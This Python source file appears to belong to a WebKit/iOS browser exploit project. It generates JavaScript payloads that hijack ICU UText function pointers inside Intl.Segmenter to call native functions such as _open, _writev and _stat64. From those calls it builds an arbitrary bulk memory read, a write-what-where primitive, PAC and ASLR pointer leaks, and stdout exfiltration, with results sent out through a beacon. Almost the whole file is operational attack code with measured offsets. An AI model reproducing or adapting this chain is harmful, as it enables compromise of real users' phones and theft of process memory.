#!/usr/bin/env python3
"""bulk.py -- the `_writev` bulk read ladder + the site-A pointer leak.

The escalation survey (`RESEARCH.md` §4.1.3) found one
`BULK-OUT` slot in the `libsystem_containermanager.__AUTH` seam table:

    _writev(fd, iovec, iovcnt)   the slab's cell 0x408 (Lemon, MEASURED)
    shape: site N -> pivot.  x0 = fd = *(ut+8), x1 = *(ut+0x10) = &iovec, x2 = 1

The slot address is never typed here: it is `table.require("_writev")`, and the
only VM-specific numbers are the table's (see offsets.json / OFFSETS-PROVENANCE).

`x2 = 1` is the rung's fixed register, and for `writev` that is exactly
`iovcnt = 1`: the *length* comes from the iovec we plant, so one walk step moves
N bytes of arbitrary memory to a descriptor instead of one.  That is the only
bulk read primitive in the family.

Rows (one document per batch; a fresh WebContent per document):

    WV0  gate   read-only: the `_writev` slot + its controls, no plant  (T0)
    WV1  self   pivot `_open` -> `_fstat64` names the fd -> `_writev` of the
                0x41-filled chunk; the host pulls the file back          (T1)
    WV1N neg    the same with `iov_base = 0xdead0000`; EFAULT, no growth  (T1)
    WV1E neg2   the same with `iov_base = 0x1000`; on Grapes the
                0xdead0000 sentinel turned out to be MAPPED (its pull was
                64 bytes of ARM64 code), so this row is the control that
                can actually fault on an unmapped page                (T1)
    WV2  dump   `_writev(fd, {pf, 0x70})` + the in-page qwords            (T2)
    WV3  dump   the UText / the live seam slab (`wv3`, `wv3s`)            (T3)
    WV4  std    `_writev(1, ...)` / `_writev(2, ...)`                     (T4)
    WV8  leak   site A `_filesec_init()` / `_opendir("/tmp")` low 32      (T8)

Design notes, all from the measured rung:

* **A fresh iterator per call.**  MEASURED (`emit.row_fcall`): site N is reached
  from the *slow* path of `RuleBasedBreakIterator::next()`, so the first
  `it.next()` of an iterator fires the site in a burst and later ones fire it
  zero times.  `emit.WVAR` (`window.WVX`) builds a fresh iterator and the pivot
  plant for every call.
* **The fd is not assumed.**  It is opened through the pivot and then *named* by
  the kernel: `_stat64(path)` gives the inode, `_fstat64` over 3..8 names the
  descriptor whose `st_ino` matches.  A burst of k opens makes k matching fds;
  the largest is kept.
* **The iovec is ours, not the UText's.**  It lives at `h+0x780` (the 8 KiB
  Float64 backing store `h`), so nothing in the UText's private tail is
  touched.  The survey suggested `ut+0x58`; `h+0x780` is the same plant with no
  invariant broken.
* **The walk is bounded.**  `utext_next32` (0x18f5142a8) calls `pf+0x20` once,
  then `chunkOffset++` and reads `chunkContents[chunkOffset]`; the burst is the
  number of characters the break walk consumes (2-3 for "a! ").  Each row
  reports the burst count it measured from `ut+0x28`.
* **The evidence is host-side.**  `V()` verifies each plant, `_fstat64` gives
  the size the kernel recorded, and the host pulls the file: bytes that were
  never in any JS string are the proof that N bytes left the process.
"""
from __future__ import annotations

import sys
from pathlib import Path

_HERE = str(Path(__file__).resolve().parent)
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)
import emit     # noqa: E402
import prims    # noqa: E402

# staging offsets inside the 8 KiB chunk buffer h (element index = byte/8)
IOV = 0x780          # {iov_base, iov_len} -- emit.WVAR's wv() uses this
PATH_A = 0x200       # "/tmp/ncwv1"
PATH_B = 0x240       # a second staged path (R2's read-back file)
STAT_B = 0x480       # a stat64 *destination*; st_ino at +8
STAT_C = 0x500       # the fstat scan destination; st_size at +0x60
OBS = 0x400          # offset into the observe array where R2 lands st_size
STAT64_SIZE = 0x90   # Darwin arm64 struct stat64 is 144 bytes, st_size +0x60
MAGIC = 0x345AD82C


def install_slots(table, slots: dict[str, tuple[int, int]]) -> None:
    """Add `{symbol: (slot, target)}` to a SlotTable the distilled JSON lacks."""
    for sym, (slot, target) in slots.items():
        if table.has(sym) and table[sym] == slot:
            continue
        table[sym] = slot
        table.targets[sym] = target
        table.provenance[sym] = "bulk.py: derived from this VM's own .54 pull"
        table.labels[sym] = "MEASURED"


def _sym(table, name):
    return table.require(name)


def _tgt(table, name):
    t = table.targets.get(name)
    if t is None:
        raise ValueError("no target recorded for %s" % name)
    return t


# --------------------------------------------------------------- T0, read-only
def row_gate(tag, table, syms=("_writev", "_write", "_stat64", "_opendir",
                               "_filesec_init", "_fstat64", "_open"),
             slab_base=None, btag=None, extra_items=()) -> str:
    """Read the slot qwords and report `st2` for each -- no plant, no trigger.

    `st2` is the page's own classifier: '2' = masked qword matches target+S,
    '1' = mismatch, 'z' = the slot reads zero.  A '1'/'z' on `_writev` closes
    R1 and the ladder falls to `_stat`/`_read`; that is the stop rule.

    `extra_items` are literal `(label, slot, target)` triples for symbols the
    distilled table does not carry (the survey's `_opendir`/`_filesec_init`
    rows); a wrong literal is harmless here because this row only reads.
    """
    items = []
    for s in syms:
        items.append("['%s',0x%xn,0x%xn]" % (s, _sym(table, s), _tgt(table, s)))
    for s, slot, target in extra_items:
        items.append("['%s',0x%xn,0x%xn]" % (s, slot, target))
    js = (
        emit.HEAD + emit.ALIAS
        + "var A=[%s],o=[],i,q,ss;" % ",".join(items)
        + "for(i=0;i<A.length;i++){q=R(A[i][1]+S);ss=st2(q,A[i][2],S);"
          "o.push(A[i][0]+'='+ss+':'+gq(q));}"
    )
    if slab_base is not None:
        # the seam table's first and last qwords, decoded in place: a re-laid
        # slab shows up as a run of auth-rebase qwords at the new base
        js += ("var x0q=R(0x%xn),xNq=R(0x%xn);"
               "o.push('slab0='+gq(x0q));o.push('slabN='+gq(xNq));"
               % (slab_base, slab_base + 0x470))
    js += ("o.push('S='+gq(S));o.push('pf='+gq(pf));o.push('ut='+gq(P.ut));"
           + "var v=['%s'].concat(o).join(':');" % tag
           + "try{window.beacon('%s/%s',v)}catch(x){}" % (btag or "NCTAG", tag)
           + "return J({v:v});})()")
    return js


# --------------------------------------------------------- T1/T2/T3/T4, writev
GATE_SYMS = ("_writev", "pivot", "_open", "_stat64", "_fstat64")


def _preamble(table, mode) -> str:
    items = []
    for s in GATE_SYMS:
        items.append("[0x%xn,0x%xn]" % (_sym(table, s), _tgt(table, s)))
    return (emit.HEAD + emit.ALIAS
            + "var A=[%s],G=[],i,q;" % ",".join(items)
            + "for(i=0;i<A.length;i++){q=R(A[i][0]+S);"
              "if(!q||(q&M)!==(A[i][1]+S))return J({e:'g',i:i,q:gq(q),s:gq(S)});"
              "G.push(q);}"
            + "var C=mk(1024),h=read64Any(addrof(C)+8n);if(!h)return J({e:'bf'});"
            + "var W=window.WVX(Q,h);W.st.wq=G[0];W.st.pv=G[1];"
            + "var r=1,xe='',K=[];")


def row_wv(tag, table, mode="self", src="h", n=0x40, path=b"/tmp/ncwv1",
           fd=3, btag=None, base=0xDEAD0000) -> str:
    """One `_writev` row.  `mode`: self | neg | dump | std.

    All native calls go through the pivot so that `x0` is a value we choose and
    the path lives in our buffer, never in the UText magic qword.
    """
    if not table.has("_writev"):
        table.require("_writev")
    h_, t_ = emit.qw(path) if path else (0, 0)
    n = n & 0xFFFFFFFF
    if n == 0:
        raise ValueError("iov_len must be non-zero (write64Any drops zero)")
    js = [_preamble(table, mode)]

    def open_scan(flags):
        # MEASURED (Grapes, 2026-12-15): with the 0x41/'A' fill one next() walks
        # ~80k UTF-16 chars looking for a sentence break, i.e. ~80k native calls
        # and ~80k fresh Intl.Segmenter/UText pairs per cl().  That GC storm
        # killed the renderer twice (EXC_BREAKPOINT in
        # MarkedSpace::stopAllocating, from JSBigInt::createFrom under
        # getOwnPropertySlotByIndex) and cost the WV2 verdict one draw.  The
        # chunk is ours, so plant the shortest sentence at its start.  The
        # first try, "a. a" (lowercase after the period), did NOT break: ICU's
        # root sentence rules suppress ATerm x Lower (abbreviation), and the
        # walk still ran ~90k chars (MEASURED: the WV2 dump at 00:52 was
        # 10 098 928 B).  "A. A" (0x00410020002e0041) is ATerm Space Upper.
        js.append("V(h,0x00410020002e0041n);")
        js.append("C[%d]=f(0x%xn);C[%d]=f(0x%xn);"
                  "K.push(W.cl(G[2],h+0x%xn,BigInt(%d)));"
                  % (PATH_A // 8, h_, PATH_A // 8 + 1, t_, PATH_A, flags))
        js.append("K.push(W.cl(G[3],h+0x%xn,h+0x%xn));"
                  "var ino=R(h+0x%xn),fd=0n;"
                  "if(!ino)return J({e:'ino'});"
                  % (PATH_A, STAT_B, STAT_B + 8))
        # FIRST match, not last: a failing `_fstat64` (EBADF) writes nothing, so
        # the buffer keeps the previous fd's inode and a last-match scan would
        # name a descriptor that was never opened (row_fdio's `fina` does the
        # same).
        #
        # 3..40, not 3..8: MEASURED on Grapes 2026-12-15 (roll ncm202 of WV1,
        # boot E88E3A03) -- the same row that found fd 3 in the first document
        # of the boot found NO fd in 3..8 in the next one, because WebKit had
        # already opened enough files that ours was >= 9 ("nofd", ino
        # 0x17005/0x17006).  A WebContent routinely holds dozens of fds.
        js.append("for(var j=3;j<41;j++){K.push(W.cl(G[4],BigInt(j),h+0x%xn));"
                  "if(!fd&&R(h+0x%xn)===ino)fd=BigInt(j)}"
                  "if(!fd)return J({e:'nofd',ino:gq(ino),s:K.join('/')});"
                  % (STAT_C, STAT_C + 8))

    if mode == "self":
        js.append("C.fill(f(0x4141414141414141n));")
        open_scan(0xA02)                      # O_RDWR|O_CREAT|O_TRUNC
        js.append("var z0=R(h+0x%xn);" % (STAT_C + 0x60))
        js.append("K.push(W.wv(fd,h,0x%xn));" % n)
        js.append("K.push(W.cl(G[4],fd,h+0x%xn));" % STAT_C)
        js.append("var z1=R(h+0x%xn);" % (STAT_C + 0x60))
        verdict = ["'%s'" % tag, "st2(G[0],0x%xn,S)" % _tgt(table, "_writev"),
                   "fd.toString(16)", "gq(ino)", "gq(z0)", "gq(z1)",
                   "gq(z1-z0)", "K.join('/')"]
    elif mode == "neg":
        # negative control: an invalid base must EFAULT, not kill the renderer
        # and not grow the file.  `base` defaults to the historical sentinel;
        # on Grapes that address is mapped (see WV1E), so the ladder also runs
        # 0x1000, which is inside __PAGEZERO.
        js.append("C.fill(f(0x4242424242424242n));")
        open_scan(0xA02)
        js.append("var z0=R(h+0x%xn);" % (STAT_C + 0x60))
        js.append("K.push(W.wv(fd,0x%xn,0x%xn));" % (base, n))
        js.append("K.push(W.cl(G[4],fd,h+0x%xn));" % STAT_C)
        js.append("var z1=R(h+0x%xn);" % (STAT_C + 0x60))
        verdict = ["'%s'" % tag, "st2(G[0],0x%xn,S)" % _tgt(table, "_writev"),
                   "fd.toString(16)", "gq(z0)", "gq(z1)", "gq(z1-z0)",
                   "K.join('/')"]
    elif mode == "dump":
        # open a fresh scratch file, dump N bytes from `src` (a page expression).
        # `u` is symbolic: the UText address only exists inside WVX.mk(), which
        # records it as st.ut for exactly this.
        if src == "u":
            src = "W.st.ut"
        open_scan(0xA02)
        js.append("K.push(W.wv(fd,%s,0x%xn));" % (src, n))
        js.append("K.push(W.cl(G[4],fd,h+0x%xn));" % STAT_C)
        js.append("var z1=R(h+0x%xn);" % (STAT_C + 0x60))
        # the first four qwords *as the page reads them*, so the host-side pull
        # can be compared byte for byte against an in-process read
        js.append("var Q4=[gq(R((%s)+0n)),gq(R((%s)+8n)),gq(R((%s)+0x10n)),"
                  "gq(R((%s)+0x18n))].join('/');" % (src, src, src, src))
        # Q4 is placed BEFORE the (long) burst list: the result payload is
        # truncated at ~200 chars MEASURED (WV2 ncm201 2026-12-15), and the
        # in-page qwords are the half of the round-trip that has to survive.
        verdict = ["'%s'" % tag, "st2(G[0],0x%xn,S)" % _tgt(table, "_writev"),
                   "fd.toString(16)", "gq(z1)", "Q4", "K.slice(0,4).join('/')",
                   "K.length"]
    elif mode == "std":
        # T4: no file at all.  fd 1 / 2; the burst count is the in-page signal,
        # the guest's own console log is the host-side one.
        js.append("C.fill(f(0x4343434343434343n));")
        js.append("K.push(W.wv(BigInt(%d),h,0x%xn));" % (fd, n))
        js.append("K.push(W.wv(BigInt(%d),h,0x%xn));" % (3 - fd, n))
        verdict = ["'%s'" % tag, "st2(G[0],0x%xn,S)" % _tgt(table, "_writev"),
                   "K.join('/')"]
    else:
        raise ValueError("unknown mode %r" % mode)

    js.append("xe=W.st.xe;var v=[%s].concat(xe?['e'+xe]:[]).join(':');"
              % ",".join(verdict))
    js.append("try{window.beacon('%s/%s',v)}catch(x){}" % (btag or "NCTAG", tag))
    js.append("return J({v:v});})()")
    return "".join(js)


# --------------------------------------- R2, write-what-where (stat64 out)
def row_statwrite(tag, table, nonce, n=0x1337, btag=None) -> str:
    """R2: make a file of size V, then `_stat64` it over a chosen address.

    `_stat64(path, buf)` copies 144 bytes of `struct stat64` to `buf`; `st_size`
    is at `+0x60`, so a file of size V lands V at `buf+0x60`.  The call goes
    through the *path* shape (x0 = our chunk's path, x1 = target-0x60, x2 = 1,
    ignored), which is the survey's Site-N shape and does not need a live fd.

    The target is chosen at run time: it is `addrof(E)+8+OBS`, i.e. inside a
    fresh PACKED_DOUBLE array's butterfly, which the page has *not* written with
    V.  The array is filled with 0x4242... so the before/after qwords are the
    page's own witness, and the same address is then read back with `_writev`
    to a second file so the host pull is a second, independent witness.

    The value is the kernel's own `st_size` (`_fstat64` after the `_writev`),
    never a JS-supplied constant: the burst may write k*N bytes, and V is
    whatever the kernel recorded.
    """
    p1 = wv_path(nonce, "t")                 # carrier + read-back in one file
    h1, t1 = emit.qw(p1)
    js = [_preamble(table, "r2")]
    # fill, then stage the path and the short sentence sentinel (the GC fix)
    js.append("C.fill(f(0x4141414141414141n));")
    js.append("C[%d]=f(0x%xn);C[%d]=f(0x%xn);V(h,0x00410020002e0041n);"
              % (PATH_A // 8, h1, PATH_A // 8 + 1, t1))
    # open the carrier and name its descriptor by inode (same scan as WV1)
    js.append("K.push(W.cl(G[2],h+0x%xn,0xA02n));" % PATH_A)
    js.append("K.push(W.cl(G[3],h+0x%xn,h+0x%xn));"
              "var ino=R(h+0x%xn),fd=0n;if(!ino)return J({e:'ino'});"
              "for(var j=3;j<41;j++){K.push(W.cl(G[4],BigInt(j),h+0x%xn));"
              "if(!fd&&R(h+0x%xn)===ino)fd=BigInt(j)}"
              "if(!fd)return J({e:'nofd',ino:gq(ino),s:K.join('/')});"
              % (PATH_A, STAT_B, STAT_B + 8, STAT_C, STAT_C + 8))
    # V = the kernel's st_size after one writev of N bytes from chunkContents
    js.append("var z0=R(h+0x%xn);" % (STAT_C + 0x60))
    js.append("K.push(W.wv(fd,h,0x%xn));" % n)
    js.append("K.push(W.cl(G[4],fd,h+0x%xn));" % STAT_C)
    js.append("var z1=R(h+0x%xn),sz=z1;" % (STAT_C + 0x60))
    # a fresh observe array; `tg` is the arbitrary address, chosen at run time
    js.append("var E=mk(256);E.fill(f(0x4242424242424242n));"
              "var tE=read64Any(addrof(E)+8n);"
              "if(!tE||(tE&7n)!==0n)return J({e:'ef'});"
              "var tg=tE+0x%xn,b0=R(tg);" % OBS)
    # THE WRITE: _stat64(path, tg-0x60) -> V at tg, 144 bytes of collateral
    js.append("K.push(W.cl(G[3],h+0x%xn,tg-0x60n));" % PATH_A)
    js.append("var a0=R(tg),ain=R(tg-0x58n),amode=R(tg-0x60n);")
    # THE READ-BACK: _writev {tg-0x60, 0x90} appends to the SAME file at z1;
    # the host parses blocks [z1, z3) and compares block+0x60 with sz.
    js.append("K.push(W.wv(fd,tg-0x60n,0x%xn));" % STAT64_SIZE)
    js.append("K.push(W.cl(G[4],fd,h+0x%xn));" % STAT_C)
    js.append("var z3=R(h+0x%xn);" % (STAT_C + 0x60))
    verdict = [
        "'%s'" % tag, "st2(G[0],0x%xn,S)" % _tgt(table, "_writev"),
        "gq(sz)", "gq(tg)", "gq(b0)", "gq(a0)", "gq(ain)", "gq(amode)",
        "gq(z1-z0)", "gq(z3-z1)", "K.join('/')",
    ]
    js.append("xe=W.st.xe;var v=[%s].concat(xe?['e'+xe]:[]).join(':');"
              % ",".join(verdict))
    js.append("try{window.beacon('%s/%s',v)}catch(x){}" % (btag or "NCTAG", tag))
    js.append("return J({v:v});})()")
    return "".join(js)


# --------------------------------------------------- T8, site-A pointer leak
def row_leak(tag, table, symbol, path=None, btag=None) -> str:
    """`segments[Symbol.iterator]()` -> first() -> site A -> `ut+0x28`.

    The durable-sink trigger (`RESEARCH.md`): `first()` is
    `bl setNativeIndex ; mov w0,#0 ; retab`, so nothing runs after the store and
    the CLONE's `chunkOffset` keeps the callee's low 32 bits.  `utext_clone`
    copies the source UText bit for bit, so the plant (NIL, pFuncs, the callee
    and, for `_opendir`, the path in the first 16 bytes) is inherited.

    The verdict reports the sink, the clone UText's address and the source
    UText's address, so the high-32 reconstruction is confirmed in one draw.
    """
    slot, tgt = _sym(table, symbol), _tgt(table, symbol)
    nl, ac = "R(pf+0x18n)", "R(pf+0x20n)"
    p0 = p1 = None
    if path:
        p0, p1 = emit.qw(path)
    js = [emit.HEAD, emit.ALIAS]
    js.append("q=R(0x%xn+S);if(!q||(q&M)!==(0x%xn+S))"
              "return J({e:'g',q:gq(q),s:gq(S)});" % (slot, tgt))
    js.append("var XS=('a! ').repeat(200),"
              "sg=new Intl.Segmenter('en',{granularity:'sentence'}).segment(XS);"
              "var bi=R(addrof(sg)+0x10n)||0n,u=bi+0x88n;"
              "if((R(u)&0xffffffffn)!==0x%xn||R(u+0x38n)!==pf)"
              "return J({e:'mg'});" % MAGIC)
    # the two live UTextFuncs copies the walk needs, then the broken fields
    js.append("var r=1;r&=V(Q+0x18n,%s);r&=V(Q+0x20n,%s);"
              "r&=V(u+0x18n,0xc000000000000000n);r&=V(u+0x38n,Q);"
              "r&=V(Q+0x48n,q);" % (nl, ac))
    if p0 is not None:
        js.append("r&=V(u+0x0n,0x%xn);r&=V(u+0x8n,0x%xn);" % (p0, p1))
    js.append("if(r!==1)return J({e:'arm'});")
    # The verdict must distinguish "leaked" from "inherited": `of0` is the
    # SOURCE's chunkOffset read immediately before the trigger, so it is printed
    # in FULL (gq), not as a 32-bit slice.  MEASURED (WV8E, Grapes, 01:54Z):
    # `_filesec_init`'s clone read 0x25800000000, whose LOW 32 bits are zero --
    # i.e. the sink kept the callee's HIGH 32 (`mov w0,#0` zeroes only w0).  The
    # high half is printed too, and d1/d2 (the iterator's UText field and the
    # value found there) are reported so a missed clone is diagnosable.
    js.append("var of0=R(u+0x28n),of=null,u2=null,it=null,xe='',d1=null,d2=null;"
              "try{it=sg[Symbol.iterator]()}catch(x){xe='x'}"
              "if(it){var cb=R(addrof(it)+0x10n)||0n,k1=cb+0x88n,kq=R(k1);"
              "d1=k1;d2=kq;"
              "if(kq&&kq>0x100000000n&&kq<0x140000000n&&(kq&7n)===0n"
              "&&(R(kq)&0xffffffffn)===0x%xn&&R(kq+0x38n)===Q){u2=kq}"
              "else if((R(k1)&0xffffffffn)===0x%xn&&R(k1+0x38n)===Q){u2=k1}"
              "if(u2)of=R(u2+0x28n);}" % (MAGIC, MAGIC))
    js.append("var v=['%s',st2(q,0x%xn,S),gq(of0),gq(of),g32(of,32),gq(u),"
              "gq(u2),gq(d1),gq(d2),gq(S),xe].join(':');" % (tag, tgt))
    js.append("try{window.beacon('%s/%s',v)}catch(x){}" % (btag or "NCTAG", tag))
    js.append("return J({v:v});})()")
    return "".join(js)


def wv_path(nonce: str, suffix: str) -> bytes:
    """The staged path a row writes: /tmp/w<nonce6><suffix> (<=15 bytes).

    The pwn's driver derives the same name, so it can pull the file back
    without knowing which row wrote it.  A fresh name per run makes the
    *negative* control meaningful: nothing else can have put bytes there.

    MEASURED defect this fixes: with `nonce[:4]` (16 bits of a time-derived
    nonce) two driver runs hours apart produced the same path, and the second
    run's `_open(O_TRUNC)` destroyed the first run's pulled evidence in the
    guest.  `nonce[:6]` is the whole 24-bit nonce; 6+6+1 = 13 bytes still fits
    the 15-byte cap.
    """
    p = ("/tmp/w%s%s" % (nonce[:6], suffix)).encode()
    if len(p) > 15:
        raise ValueError("staged path is at most 15 bytes: %r" % p)
    return p


def build(table, nonce: str = "000000", run: str = "lc2"):
    """-> ({tag: js}, [(batch, [tag, ...]), ...]) for the WV ladder."""
    rows = {}
    P1, PN, PE, PF, PU, PS, PB = (wv_path(nonce, s)
                                  for s in "1nefusb")
    syms = [s for s in ("_writev", "_write", "_stat64", "_opendir",
                        "_filesec_init", "_fstat64", "_open") if table.has(s)]
    # No literal probe addresses: every slot read here comes from the resolved
    # table, so a re-laid slab shows up as st2='1'/'z' on the table's own row
    # rather than as a second, guessed address.
    extra = []

    # ---- T0: read-only gate ------------------------------------------------
    rows["g0"] = row_gate("g0", table, syms=syms, btag=run,
                          slab_base=table.producer, extra_items=extra)
    batches = [("WV0", ["g0"])]

    # ---- T1: self-test, then the EFAULT negative control -------------------
    # Both rows ride in ONE document: a document costs a 10-minute landing draw
    # on this VM, and the two rows are independent (each builds its own chunk
    # buffer, its own path and its own descriptors).
    rows["wv1"] = row_wv("wv1", table, mode="self", path=P1, btag=run)
    rows["wv1n"] = row_wv("wv1n", table, mode="neg", path=PN, btag=run)
    # the sentinel 0xdead0000 is MAPPED on Grapes (WV1 ncm201 2026-12-15:
    # 1197120 bytes of ARM64 code), so the EFAULT control needs a page that is
    # really unmapped: 0x1000, inside __PAGEZERO.
    rows["wv1e"] = row_wv("wv1e", table, mode="neg", path=PE, base=0x1000,
                          btag=run)
    batches += [("WV1", ["wv1", "wv1n"]), ("WV1N", ["wv1n"]),
                ("WV1E", ["wv1e"])]

    # ---- T2: the first arbitrary read (pf) --------------------------------
    rows["wv2"] = row_wv("wv2", table, mode="dump", src="pf", n=0x70,
                         path=PF, btag=run)

    # ---- T3: the UText + the live seam slab (per-renderer PAC) ------------
    rows["wv3"] = row_wv("wv3", table, mode="dump", src="u", n=0x90,
                         path=PU, btag=run)
    rows["wv3s"] = row_wv("wv3s", table, mode="dump",
                          src="(0x%xn+S)" % table.require("_write"), n=0x40,
                          path=PS, btag=run)
    # three dumps, one document (the third one *is* the live-slot readback that
    # has to happen in the renderer that planted, so it must share the draw)
    batches += [("WV2", ["wv2", "wv3", "wv3s"]), ("WV3", ["wv3"]),
                ("WV3S", ["wv3s"])]

    # ---- R2: write-what-where, then read the same address back -----------
    rows["wv5"] = row_statwrite("wv5", table, nonce, btag=run)

    # ---- R1: bulk-dump the whole 0x478-byte seam slab ---------------------
    # The slab is the live, PAC-signed slot table.  A dump gives every cell's
    # current signed qword, i.e. every div-0 callable, not only the five the
    # distilled table names.  Same read shape as WV3S, bigger N.
    if table.producer:
        rows["wv6"] = row_wv("wv6", table, mode="dump",
                             src="(0x%xn+S)" % table.producer,
                             n=0x478, path=PB, btag=run)

    # ---- T4: no-file exfil (stdout / stderr) ------------------------------
    rows["wv4"] = row_wv("wv4", table, mode="std", fd=1, btag=run)
    batches += [("WV4", ["wv4"])]

    # R2 (wv5) and the slab dump (wv6) ride together: both are cheap once the
    # sentinel shortens the walk, and a landing is the expensive unit.  wv6 is
    # first so its verdict/beacon exists even if the R2 write disturbs the row.
    if "wv6" in rows:
        batches += [("WVS", ["wv6"]), ("WVR", ["wv5"]),
                    ("WVRW", ["wv6", "wv5"])]
    else:
        batches += [("WVR", ["wv5"])]

    # ---- T8: the site-A pointer leak --------------------------------------
    tags8 = []
    for sym, p in (("_filesec_init", None), ("_opendir", b"/tmp")):
        if not table.has(sym):
            continue
        tag = "lk_" + sym.lstrip("_")
        try:
            rows[tag] = row_leak(tag, table, sym, path=p, btag=run)
            tags8.append(tag)
        except Exception:                               # noqa: BLE001
            pass
    if tags8:
        batches += [("WV8", tags8)]
        # One document carries both T8 leak rows AND the true-EFAULT control:
        # a landing is the expensive unit (one draw ~6-7 min, ~50% delivered),
        # and these three rows are independent (each builds its own chunk
        # buffer, path and descriptors; the leak rows use their own segmenter).
        batches += [("WV8E", tags8 + ["wv1e"])]
    return rows, batches


if __name__ == "__main__":
    import offsets
    t = offsets.resolve("iPhone99,11", "24A446")
    r, b = build(t)
    for tag, js in r.items():
        print(tag, len(js), "bytes")
    print(b)
